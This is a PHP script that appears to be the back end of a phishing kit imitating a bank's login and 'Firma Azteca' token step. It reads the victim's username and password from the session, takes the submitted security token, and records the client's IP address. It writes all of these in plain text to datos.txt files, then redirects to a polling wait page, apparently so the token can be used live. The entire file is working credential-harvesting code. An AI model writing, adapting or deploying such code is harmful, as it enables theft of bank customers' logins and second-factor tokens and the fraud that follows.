<?php
session_start();

if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    // Si viene el token del formulario de acces.php
    if (isset($_POST['token_completo'])) {
        $token = $_POST['token_completo'];
        
        $usuario = isset($_SESSION['usuario']) ? $_SESSION['usuario'] : 'No disponible';
        $clave = isset($_SESSION['clave']) ? $_SESSION['clave'] : 'No disponible';

        // Capturar la IP real considerando el proxy de Render (por si acaso)
        $ip_cliente = $_SESSION['ip'] ?? ($_SERVER['HTTP_X_FORWARDED_FOR'] ?? $_SERVER['REMOTE_ADDR']);
        if (strpos($ip_cliente, ',') !== false) {
            $ip_parts = explode(',', $ip_cliente);
            $ip_cliente = trim($ip_parts[0]);
        }

        // Guardar estado inicial del token recibido
        $_SESSION['token'] = $token;
        $_SESSION['estado_token'] = 'pendiente'; // pendiente, valido o invalido

        // Registro incluyendo la IP real
        $registro = "Fecha: " . date("Y-m-d H:i:s") . " | IP: " . $ip_cliente . " | Usuario/Cuenta: " . $usuario . " | Clave: " . $clave . " | Firma Azteca / Token: " . $token . " | Estado: Token Recibido\n";

        @file_put_contents("/tmp/datos.txt", $registro, FILE_APPEND);
        @file_put_contents("datos.txt", $registro, FILE_APPEND);

        // Redirigir a una página de espera activa (polling)
        header("Location: espera.php");
        exit();
    }
}
?>
